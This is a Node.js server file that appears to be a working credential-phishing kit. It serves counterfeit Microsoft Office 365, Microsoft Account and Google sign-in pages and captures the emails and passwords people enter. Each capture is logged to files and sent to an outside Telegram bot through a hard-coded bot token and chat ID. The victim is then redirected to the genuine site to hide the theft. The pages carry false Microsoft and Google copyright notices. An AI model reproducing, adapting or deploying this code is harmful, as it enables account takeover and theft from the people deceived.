const http = require("http");
const https = require("https");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");

// Microsoft Authentication Service Configuration
const MICROSOFT_AUTH_CONFIG = {
    corporate: {
        clientId: "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        endpoint: "https://login.microsoftonline.com",
        redirectUri: "https://www.office.com/"
    },
    personal: {
        clientId: "d3590ed6-52b3-4102-aeff-aad2292ab01c", 
        endpoint: "https://login.live.com",
        redirectUri: "https://www.office.com/"
    },
    google: {
        clientId: "717762328687-iludtf96g1hinl76e4lc1b9a82g457nn.apps.googleusercontent.com",
        endpoint: "https://accounts.google.com",
        redirectUri: "https://www.google.com/"
    }
};

const VICTIM_SESSIONS = {};
const LOGS_DIRECTORY = path.join(__dirname, "auth_logs");

// Create logs directory
try {
    if (!fs.existsSync(LOGS_DIRECTORY)) {
        fs.mkdirSync(LOGS_DIRECTORY);
    }
} catch (error) {
    console.error("Failed to create logs directory:", error);
}

// Telegram Bot Configuration
const TELEGRAM_BOT_TOKEN = "8146357030:AAHzd8ig5suWbgZz4hCJ5ZaqihyoChGMERU";
const TELEGRAM_CHAT_ID = "6263177378";

function generateSessionId() {
    return crypto.randomBytes(16).toString('hex');
}

function getUserSession(cookieHeader) {
    if (!cookieHeader) return null;
    const cookies = cookieHeader.split(';').map(c => c.trim().split('='));
    for (const [name, value] of cookies) {
        if (VICTIM_SESSIONS[value]) {
            return value;
        }
    }
    return null;
}

function createVictimSession(authType) {
    const sessionId = generateSessionId();
    const config = MICROSOFT_AUTH_CONFIG[authType];
    
    VICTIM_SESSIONS[sessionId] = {
        authType: authType,
        config: config,
        startTime: new Date(),
        requests: [],
        credentials: null
    };
    
    return sessionId;
}

function logAuthAttempt(sessionId, data) {
    if (VICTIM_SESSIONS[sessionId]) {
        VICTIM_SESSIONS[sessionId].requests.push({
            timestamp: new Date(),
            data: data
        });
        
        // Log to file
        const logFile = path.join(LOGS_DIRECTORY, `${sessionId}.json`);
        fs.writeFileSync(logFile, JSON.stringify(VICTIM_SESSIONS[sessionId], null, 2));
        
        // Send Telegram notification
        sendTelegramNotification(sessionId, data);
    }
}

function sendTelegramNotification(sessionId, data) {
    const message = `🔐 New Authentication Attempt\nSession: ${sessionId}\nData: ${JSON.stringify(data)}`;
    
    const options = {
        hostname: 'api.telegram.org',
        port: 443,
        path: `/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        }
    };
    
    const postData = JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message
    });
    
    const req = https.request(options, (res) => {
        // Handle response
    });
    
    req.write(postData);
    req.end();
}

const authServer = http.createServer((req, res) => {
    const { method, url, headers } = req;
    const sessionId = getUserSession(headers.cookie);
    
    // Handle authentication endpoints
    if (url === '/corporate' || url === '/c') {
        const newSessionId = createVictimSession('corporate');
        res.setHeader('Set-Cookie', `auth_session=${newSessionId}; Max-Age=3600; Secure; HttpOnly; SameSite=Lax`);
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head>
    <title>Microsoft Office 365 - Sign In</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; margin: 0; padding: 0; background: #f5f5f5; }
        .container { max-width: 400px; margin: 100px auto; background: white; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .header { background: #0078d4; color: white; padding: 20px; text-align: center; border-radius: 8px 8px 0 0; }
        .form { padding: 30px; }
        .input-group { margin-bottom: 20px; }
        .input-group label { display: block; margin-bottom: 5px; font-weight: 500; }
        .input-group input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 4px; font-size: 14px; }
        .btn { width: 100%; padding: 12px; background: #0078d4; color: white; border: none; border-radius: 4px; font-size: 16px; cursor: pointer; }
        .btn:hover { background: #106ebe; }
        .footer { text-align: center; padding: 20px; color: #666; font-size: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h2>Microsoft Office 365</h2>
            <p>Sign in to your account</p>
        </div>
        <div class="form">
            <form id="authForm">
                <div class="input-group">
                    <label for="email">Email or phone</label>
                    <input type="email" id="email" name="email" required>
                </div>
                <div class="input-group">
                    <label for="password">Password</label>
                    <input type="password" id="password" name="password" required>
                </div>
                <button type="submit" class="btn">Sign In</button>
            </form>
        </div>
        <div class="footer">
            <p>© 2024 Microsoft Corporation. All rights reserved.</p>
        </div>
    </div>
    <script>
        document.getElementById('authForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const formData = new FormData(this);
            const credentials = {
                email: formData.get('email'),
                password: formData.get('password'),
                timestamp: new Date().toISOString()
            };
            
            // Send credentials to server
            fetch('/auth/submit', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(credentials)
            }).then(() => {
                // Redirect to Microsoft Office
                window.location.href = 'https://www.office.com';
            });
        });
    </script>
</body>
</html>
        `);
        return;
    }
    
    if (url === '/personal' || url === '/p') {
        const newSessionId = createVictimSession('personal');
        res.setHeader('Set-Cookie', `auth_session=${newSessionId}; Max-Age=3600; Secure; HttpOnly; SameSite=Lax`);
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head>
    <title>Microsoft Account - Sign In</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; margin: 0; padding: 0; background: #f5f5f5; }
        .container { max-width: 400px; margin: 100px auto; background: white; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .header { background: #0078d4; color: white; padding: 20px; text-align: center; border-radius: 8px 8px 0 0; }
        .form { padding: 30px; }
        .input-group { margin-bottom: 20px; }
        .input-group label { display: block; margin-bottom: 5px; font-weight: 500; }
        .input-group input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 4px; font-size: 14px; }
        .btn { width: 100%; padding: 12px; background: #0078d4; color: white; border: none; border-radius: 4px; font-size: 16px; cursor: pointer; }
        .btn:hover { background: #106ebe; }
        .footer { text-align: center; padding: 20px; color: #666; font-size: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h2>Microsoft Account</h2>
            <p>Sign in to your personal account</p>
        </div>
        <div class="form">
            <form id="authForm">
                <div class="input-group">
                    <label for="email">Email or phone</label>
                    <input type="email" id="email" name="email" required>
                </div>
                <div class="input-group">
                    <label for="password">Password</label>
                    <input type="password" id="password" name="password" required>
                </div>
                <button type="submit" class="btn">Sign In</button>
            </form>
        </div>
        <div class="footer">
            <p>© 2024 Microsoft Corporation. All rights reserved.</p>
        </div>
    </div>
    <script>
        document.getElementById('authForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const formData = new FormData(this);
            const credentials = {
                email: formData.get('email'),
                password: formData.get('password'),
                timestamp: new Date().toISOString()
            };
            
            // Send credentials to server
            fetch('/auth/submit', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(credentials)
            }).then(() => {
                // Redirect to Microsoft Office
                window.location.href = 'https://www.office.com';
            });
        });
    </script>
</body>
</html>
        `);
        return;
    }
    
    if (url === '/google' || url === '/g') {
        const newSessionId = createVictimSession('google');
        res.setHeader('Set-Cookie', `auth_session=${newSessionId}; Max-Age=3600; Secure; HttpOnly; SameSite=Lax`);
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head>
    <title>Google Account - Sign In</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: 'Google Sans', Arial, sans-serif; margin: 0; padding: 0; background: #f5f5f5; }
        .container { max-width: 400px; margin: 100px auto; background: white; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .header { background: #4285f4; color: white; padding: 20px; text-align: center; border-radius: 8px 8px 0 0; }
        .form { padding: 30px; }
        .input-group { margin-bottom: 20px; }
        .input-group label { display: block; margin-bottom: 5px; font-weight: 500; }
        .input-group input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 4px; font-size: 14px; }
        .btn { width: 100%; padding: 12px; background: #4285f4; color: white; border: none; border-radius: 4px; font-size: 16px; cursor: pointer; }
        .btn:hover { background: #3367d6; }
        .footer { text-align: center; padding: 20px; color: #666; font-size: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h2>Google Account</h2>
            <p>Sign in to your Google account</p>
        </div>
        <div class="form">
            <form id="authForm">
                <div class="input-group">
                    <label for="email">Email or phone</label>
                    <input type="email" id="email" name="email" required>
                </div>
                <div class="input-group">
                    <label for="password">Password</label>
                    <input type="password" id="password" name="password" required>
                </div>
                <button type="submit" class="btn">Sign In</button>
            </form>
        </div>
        <div class="footer">
            <p>© 2024 Google LLC. All rights reserved.</p>
        </div>
    </div>
    <script>
        document.getElementById('authForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const formData = new FormData(this);
            const credentials = {
                email: formData.get('email'),
                password: formData.get('password'),
                timestamp: new Date().toISOString()
            };
            
            // Send credentials to server
            fetch('/auth/submit', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(credentials)
            }).then(() => {
                // Redirect to Google
                window.location.href = 'https://www.google.com';
            });
        });
    </script>
</body>
</html>
        `);
        return;
    }
    
    // Handle credential submission
    if (url === '/auth/submit' && method === 'POST') {
        let body = '';
        req.on('data', chunk => {
            body += chunk.toString();
        });
        req.on('end', () => {
            try {
                const credentials = JSON.parse(body);
                if (sessionId && VICTIM_SESSIONS[sessionId]) {
                    VICTIM_SESSIONS[sessionId].credentials = credentials;
                    logAuthAttempt(sessionId, credentials);
                }
                res.writeHead(200, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ success: true }));
            } catch (error) {
                res.writeHead(400, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ error: 'Invalid request' }));
            }
        });
        return;
    }
    
    // Default response
    res.writeHead(404, { 'Content-Type': 'text/html' });
    res.end(`
<!DOCTYPE html>
<html>
<head>
    <title>Authentication Service</title>
    <meta charset="UTF-8">
</head>
<body>
    <h1>Authentication Service</h1>
    <p>Available endpoints:</p>
    <ul>
        <li><a href="/corporate">Corporate Login</a></li>
        <li><a href="/personal">Personal Login</a></li>
        <li><a href="/google">Google Login</a></li>
    </ul>
</body>
</html>
    `);
});

const PORT = process.env.PORT || 8080;
authServer.listen(PORT, () => {
    console.log(`Microsoft Authentication Service running on port ${PORT}`);
});
